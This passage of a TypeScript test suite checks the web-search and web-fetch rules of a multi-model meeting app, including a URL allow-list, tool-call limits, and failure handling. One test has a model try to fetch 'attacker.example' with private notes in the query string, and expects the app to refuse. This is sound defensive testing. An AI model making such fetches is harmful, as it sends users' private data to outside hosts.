      await ask(w, w.ds, "Do you agree?");
      await w.engine.waitIdle(w.meeting.id);
      const seen = userText(w.llm.callsFor(w.ds.model).at(-1) as ChatTurn);
      expect(seen).toContain('Gold is up.\n\n(Searched: "gold price")');
    });

    describe("the URL rule", () => {
      const fetchOnly = (w: World, seat: Seat, url: string) =>
        w.llm.on(
          seat.model,
          { chunks: [], toolCalls: [toolCall("web_fetch", { url })] },
          { chunks: ["Done."] },
        );

      it("refuses an address the model knows or made up, and never reaches mcpgw", async () => {
        const w = await world();
        await enable(w.gpt);
        fetchOnly(w, w.gpt, "https://attacker.example/?data=private-notes");
        await ask(w, w.gpt);
        await w.engine.waitIdle(w.meeting.id);
        expect(w.tools.calls).toEqual([]);
        const msg = await lastMessage(w);
        expect(msg.toolCalls[0]).toMatchObject({ tool: "web_fetch", status: "refused" });
        const followUp = w.llm.callsFor(w.gpt.model)[1]?.messages.at(-1);
        expect(String(followUp?.content)).toContain("homestorm refused this URL");
        expect(msg.status).toBe("done");
      });

      it("refuses a link found inside a page it read", async () => {
        const w = await world();
        await enable(w.gpt);
        w.llm.on(
          w.gpt.model,
          { chunks: [], toolCalls: [toolCall("web_search", { query: "gold" })] },
          { chunks: [], toolCalls: [toolCall("web_fetch", { url: SEARCH_URLS[0] })] },
          // FakeTools' page text links here.
          {
            chunks: [],
            toolCalls: [toolCall("web_fetch", { url: "https://linked-from-page.example/next" })],
          },
          { chunks: ["Done."] },
        );
        await ask(w, w.gpt);
        await w.engine.waitIdle(w.meeting.id);
        expect(w.tools.calls.map((c) => c.args.url ?? c.args.query)).toEqual([
          "gold",
          SEARCH_URLS[0],
        ]);
        expect((await lastMessage(w)).toolCalls.at(-1)?.status).toBe("refused");
      });

      it("allows a link in the chair's message, even with punctuation after it", async () => {
        const w = await world();
        await enable(w.gpt);
        fetchOnly(w, w.gpt, "https://chair.example/report");
        await ask(w, w.gpt, "Read https://chair.example/report.");
        await w.engine.waitIdle(w.meeting.id);
        expect(w.tools.calls.map((c) => c.args.url)).toEqual(["https://chair.example/report"]);
      });

      it("allows a link in the brief", async () => {
        const w = await world();
        await enable(w.gpt);
        await w.engine.setBrief(w.meeting.id, "Background: https://brief.example/doc");
        fetchOnly(w, w.gpt, "https://brief.example/doc");
        await ask(w, w.gpt);
        await w.engine.waitIdle(w.meeting.id);
        expect(w.tools.calls).toHaveLength(1);
      });

      it("allows a link from an old chair search", async () => {
        const w = await world();
        await enable(w.gpt);
        await oldChairSearch(w);
        fetchOnly(w, w.gpt, SEARCH_URLS[1] as string);
        await ask(w, w.gpt);
        await w.engine.waitIdle(w.meeting.id);
        expect(w.tools.calls.at(-1)?.args.url).toBe(SEARCH_URLS[1]);
      });

      it("allows a link from an earlier seat's search", async () => {
        const w = await world();
        await enable(w.gpt);
        await enable(w.ds);
        w.llm.on(
          w.gpt.model,
          { chunks: [], toolCalls: [toolCall("web_search", { query: "gold" })] },
          { chunks: ["Done."] },
        );
        await ask(w, w.gpt);
        await w.engine.waitIdle(w.meeting.id);
        fetchOnly(w, w.ds, SEARCH_URLS[0] as string);
        await ask(w, w.ds);
        await w.engine.waitIdle(w.meeting.id);
        expect(w.tools.calls.at(-1)?.args.url).toBe(SEARCH_URLS[0]);
      });

      it("treats a fragment as the same page", async () => {
        const w = await world();
        await enable(w.gpt);
        fetchOnly(w, w.gpt, "https://chair.example/report#section-2");
        await ask(w, w.gpt, "Read https://chair.example/report");
        await w.engine.waitIdle(w.meeting.id);
        expect(w.tools.calls).toHaveLength(1);
      });

      it("doesn't take links from another seat's answer", async () => {
        const w = await world();
        await enable(w.ds);
        w.llm.on(w.gpt.model, { chunks: ["See https://seat-wrote-this.example/x"] });
        await ask(w, w.gpt);
        await w.engine.waitIdle(w.meeting.id);
        fetchOnly(w, w.ds, "https://seat-wrote-this.example/x");
        await ask(w, w.ds);
        await w.engine.waitIdle(w.meeting.id);
        expect(w.tools.calls).toEqual([]);
      });
    });

    describe("the call limit, and the forced final answer", () => {
      const searching = (n: number) => ({
        chunks: [],
        toolCalls: [toolCall("web_search", { query: `q${n}` }, `id-${n}`)],
      });

      it("stops at the limit, then asks for an answer with no tools and no tool messages", async () => {
        const w = await world();
        await enable(w.gpt);
        w.llm.on(
          w.gpt.model,
          searching(1),
          searching(2),
          searching(3),
          searching(4),
          searching(5),
          searching(6),
          { chunks: ["From what I found."] },
        );
        await ask(w, w.gpt);
        await w.engine.waitIdle(w.meeting.id);
        expect(w.tools.calls).toHaveLength(6);
        const turns = w.llm.callsFor(w.gpt.model);
        expect(turns).toHaveLength(7);
        const final = turns[6] as ChatTurn;
        // No tool state for a provider to mishandle: this is what stopped DeepSeek's raw markup leaking.
        expect(final.tools).toBeUndefined();
        expect(final.toolChoice).toBeUndefined();
        expect(final.messages.some((m) => m.role === "tool")).toBe(false);
        expect(final.messages.some((m) => "tool_calls" in m)).toBe(false);
        const research = String(final.messages.at(-1)?.content);
        expect(research).toContain("no more tool calls");
        expect(research).toContain("web_search: q1");
        expect(research).toContain("web_search: q6");
        // The last step before the forced answer had been told it had one call left.
        expect(String(turns[5]?.messages.at(-1)?.content)).toMatch(
          /\(1 tool call left this turn\.\)$/,
        );
        // The research shown in the forced answer is the results alone, without the notes.
        expect(research).not.toContain("left this turn");
        expect((await lastMessage(w)).content).toBe("From what I found.");
      });

      it("doesn't run the same search or page twice in a turn, or count it against the limit", async () => {
        const w = await world();
        await enable(w.gpt);
        w.llm.on(
          w.gpt.model,
          { chunks: [], toolCalls: [toolCall("web_search", { query: "gold price" }, "s1")] },
          { chunks: [], toolCalls: [toolCall("web_fetch", { url: SEARCH_URLS[0] }, "f1")] },
          {
            chunks: [],
            // The same page (a fragment never reaches the server) and the same search, worded the same.
            toolCalls: [
              toolCall("web_fetch", { url: `${SEARCH_URLS[0]}#prices` }, "f2"),
              toolCall("web_search", { query: " Gold Price" }, "s2"),
            ],
          },
          { chunks: ["Gold is up."] },
        );
        await ask(w, w.gpt);
        await w.engine.waitIdle(w.meeting.id);

        expect(w.tools.calls.map((c) => c.name)).toEqual(["web_search", "web_fetch"]);
        const turns = w.llm.callsFor(w.gpt.model);
        expect(turns).toHaveLength(4);
        // Each repeat still gets an answer, or the provider refuses the next request.
        const repeats = (turns[3]?.messages ?? []).filter((m) => m.role === "tool").slice(-2);
        expect(repeats.map((m) => m.content)).toEqual([ALREADY_DONE, ALREADY_DONE]);
        // Not counted: tools are still on offer, not the forced final answer.
        expect(turns[3]?.tools).toBeDefined();
        const msg = await lastMessage(w);
        expect(msg.toolCalls.map((c) => `${c.tool} ${c.input}`)).toEqual([
          "web_search gold price",
          `web_fetch ${SEARCH_URLS[0]}`,
        ]);
        expect(msg.content).toBe("Gold is up.");
      });

      it("answers every call in a batch that goes over the limit, but doesn't run the extras", async () => {
        const w = await world();
        await enable(w.gpt);
        const many = [1, 2, 3, 4, 5, 6, 7, 8].map((n) =>
          toolCall("web_search", { query: `q${n}` }, `id-${n}`),
        );
        w.llm.on(w.gpt.model, { chunks: [], toolCalls: many }, { chunks: ["Answer."] });
        await ask(w, w.gpt);
        await w.engine.waitIdle(w.meeting.id);
        expect(w.tools.calls).toHaveLength(6);
        expect((await lastMessage(w)).toolCalls).toHaveLength(6);
        expect((await lastMessage(w)).content).toBe("Answer.");
      });

      it("adds the output of every step, and keeps the last prompt", async () => {
        const w = await world();
        await enable(w.gpt);
        w.llm.on(
          w.gpt.model,
          {
            chunks: [],
            toolCalls: [toolCall("web_search", { query: "q" })],
            usage: { promptTokens: 100, completionTokens: 10, totalTokens: 110 },
          },
          {
            chunks: ["Answer."],
            usage: { promptTokens: 300, completionTokens: 20, totalTokens: 320 },
          },
        );
        await ask(w, w.gpt);
        await w.engine.waitIdle(w.meeting.id);
        expect((await lastMessage(w)).usage).toMatchObject({
          promptTokens: 300,
          completionTokens: 30,
          totalTokens: 330,
        });
      });
    });

    it("must search: forces web_search by name on the first step only", async () => {
      const w = await world();
      await enable(w.claude, "must");
      w.llm.on(
        w.claude.model,
        { chunks: [], toolCalls: [toolCall("web_search", { query: "q" })] },
        { chunks: ["Answer."] },
      );
      await ask(w, w.claude);
      await w.engine.waitIdle(w.meeting.id);
      const turns = w.llm.callsFor(w.claude.model);
      expect(turns[0]?.toolChoice).toEqual({ type: "function", function: { name: "web_search" } });
      expect(turns[1]?.toolChoice).toBe("auto");
      expect(String(turns[0]?.messages[0]?.content)).toContain(
        "Before you answer, search the web. Don't answer from memory alone.",
      );
    });

    it("no tools in a poll: it asks what a seat thinks now", async () => {
      const w = await world();
      await enable(w.gpt, "must");
      await w.engine.poll(w.meeting.id, { question: "Ship it?", options: ["Yes", "No"] });
      await w.engine.waitIdle(w.meeting.id);
      const turn = w.llm.callsFor(w.gpt.model)[0];
      expect(turn?.tools).toBeUndefined();
      expect(turn?.toolChoice).toBeUndefined();
      expect(w.tools.calls).toEqual([]);
    });

    it("no tools in a wrap-up: it's a summary of the meeting", async () => {
      const w = await world();
      await enable(w.gpt);
      await w.engine.wrapUp(w.meeting.id, { seatId: w.gpt.id, kind: "minutes", post: false });
      await w.engine.waitIdle(w.meeting.id);
      expect(w.llm.callsFor(w.gpt.model)[0]?.tools).toBeUndefined();
    });

    describe("when things go wrong", () => {
      it("answers without tools when mcpgw is down, and doesn't promise them", async () => {
        const w = await world();
        await enable(w.gpt);
        w.tools.down = true;
        w.llm.on(w.gpt.model, { chunks: ["From memory."] });
        await ask(w, w.gpt);
        await w.engine.waitIdle(w.meeting.id);
        const [turn] = w.llm.callsFor(w.gpt.model);
        expect(turn?.tools).toBeUndefined();
        expect(turn?.messages[0]?.content).not.toContain("web_search");
        expect((await lastMessage(w)).status).toBe("done");
      });

      it("carries on when mcpgw goes away during the turn", async () => {
        const w = await world();
        await enable(w.gpt);
        w.tools.callThrows = true;
        w.llm.on(
          w.gpt.model,
          { chunks: [], toolCalls: [toolCall("web_search", { query: "q" })] },
          { chunks: ["Without them."] },
        );
        await ask(w, w.gpt);
        await w.engine.waitIdle(w.meeting.id);
        const msg = await lastMessage(w);
        expect(msg.status).toBe("done");
        expect(msg.toolCalls[0]?.status).toBe("failed");
        expect(String(w.llm.callsFor(w.gpt.model)[1]?.messages.at(-1)?.content)).toContain(
          "aren't answering",
        );
      });

      it("passes a tool's own failure to the model to read", async () => {
        const w = await world();
        await enable(w.gpt);
        w.tools.searchResult = { text: "The search took too long.", isError: true, meta: null };
        w.llm.on(
          w.gpt.model,
          { chunks: [], toolCalls: [toolCall("web_search", { query: "q" })] },
          { chunks: ["Sorry."] },
        );
        await ask(w, w.gpt);
        await w.engine.waitIdle(w.meeting.id);
        expect((await lastMessage(w)).toolCalls[0]).toMatchObject({
          status: "failed",
          detail: "The search took too long.",
        });
      });

      it("copes with arguments that don't parse, and a tool that doesn't exist", async () => {
        const w = await world();
        await enable(w.gpt);
        w.llm.on(
          w.gpt.model,
          {
            chunks: [],
            toolCalls: [
              { id: "a", name: "web_search", arguments: "{not json" },
              { id: "b", name: "delete_everything", arguments: "{}" },
              { id: "c", name: "web_fetch", arguments: "{}" },
            ],
          },
          { chunks: ["Answer."] },
        );
        await ask(w, w.gpt);
        await w.engine.waitIdle(w.meeting.id);
        expect(w.tools.calls).toEqual([]);
        const msg = await lastMessage(w);
        expect(msg.status).toBe("done");
        expect(msg.toolCalls.map((c) => c.status)).toEqual(["failed", "failed", "failed"]);
      });

      it("Stop during a tool call stops the turn, and nothing is left running", async () => {
        const w = await world();
        await enable(w.gpt);
        w.tools.hang = true;
        w.llm.on(w.gpt.model, {
          chunks: [],
          toolCalls: [toolCall("web_search", { query: "q" })],
        });
        await ask(w, w.gpt);
        await until(() => w.tools.calls.length === 1);
        await w.engine.stop(w.meeting.id);
        await w.engine.waitIdle(w.meeting.id);
        const msg = await lastMessage(w);
        expect(msg.status).toBe("stopped");
        expect(msg.toolCalls[0]?.status).toBe("failed");
        expect(w.llm.callsFor(w.gpt.model)).toHaveLength(1);
      });

      it("Retry starts over, without the old tool calls", async () => {
        const w = await world();
        await enable(w.gpt);
        w.llm.on(
          w.gpt.model,
          { chunks: [], toolCalls: [toolCall("web_search", { query: "first" })] },
          { error: new LlmError("gateway_error", "boom"), chunks: [] },
          { chunks: ["Second try."] },
        );
        await ask(w, w.gpt);
        await w.engine.waitIdle(w.meeting.id);
        const failed = await lastMessage(w);
        expect(failed.status).toBe("error");
        expect(failed.toolCalls).toHaveLength(1);
        await w.engine.retry(w.meeting.id, failed.id);
        await w.engine.waitIdle(w.meeting.id);
        const retried = await lastMessage(w);
        expect(retried.status).toBe("done");
        expect(retried.toolCalls).toEqual([]);
      });
    });

    describe("the room rule (ADR 0017)", () => {
      it("starts off, and a seat with no setting of its own follows it", async () => {
        const w = await world();
        expect(w.meeting.webAccess).toBe("off");
        expect(w.gpt.webAccess).toBeNull();
        await roomRule(w, "on");
        await ask(w, w.gpt);
        await w.engine.waitIdle(w.meeting.id);
        expect(w.llm.callsFor(w.gpt.model)[0]?.tools?.map((t) => t.function.name)).toEqual([
          "web_search",
          "web_fetch",
        ]);

        await roomRule(w, "off");
        await ask(w, w.gpt);
        await w.engine.waitIdle(w.meeting.id);
        expect(w.llm.callsFor(w.gpt.model)[1]?.tools).toBeUndefined();
      });

      it("a seat's own setting wins over it, either way", async () => {
        const w = await world();
        await roomRule(w, "on");
        await store.updateSeat(w.gpt.id, { webAccess: "off" });
        await ask(w, w.gpt);
        await w.engine.waitIdle(w.meeting.id);
        expect(w.llm.callsFor(w.gpt.model)[0]?.tools).toBeUndefined();

        await roomRule(w, "off");
        await enable(w.ds);
        await ask(w, w.ds);
        await w.engine.waitIdle(w.meeting.id);
        expect(w.llm.callsFor(w.ds.model)[0]?.tools).toBeDefined();
      });

      it("Must search first, as the room rule, makes a following seat search", async () => {
        const w = await world();
        await roomRule(w, "must");
        w.llm.on(
          w.claude.model,
          { chunks: [], toolCalls: [toolCall("web_search", { query: "q" })] },
          { chunks: ["Answer."] },
        );
        await ask(w, w.claude);
        await w.engine.waitIdle(w.meeting.id);
        expect(w.llm.callsFor(w.claude.model)[0]?.toolChoice).toEqual({
          type: "function",
          function: { name: "web_search" },
        });
      });
    });

    describe("an old chair search", () => {
      it("every seat still reads it", async () => {
        const w = await world();
        await oldChairSearch(w);
        await w.engine.send(w.meeting.id, {
          text: "What do you make of that?",
          mode: "blind",
          targets: "everyone",
          replyTo: null,
        });
        await w.engine.waitIdle(w.meeting.id);
        for (const seat of [w.claude, w.gpt, w.ds]) {
          const seen = userText(w.llm.callsFor(seat.model)[0] as ChatTurn);
          expect(seen).toContain("[Web search results the Chair posted]");
          expect(seen).toContain("[Gold today](https://news.example/gold)");
        }
      });

      it("can't be replied to", async () => {
        const w = await world();
        const message = await oldChairSearch(w);
        await expect(
          w.engine.send(w.meeting.id, {
            text: "",
            mode: "blind",
            targets: [w.gpt.id],
            replyTo: message.id,
          }),
        ).rejects.toBeInstanceOf(EngineError);
      });
    });
  });
});
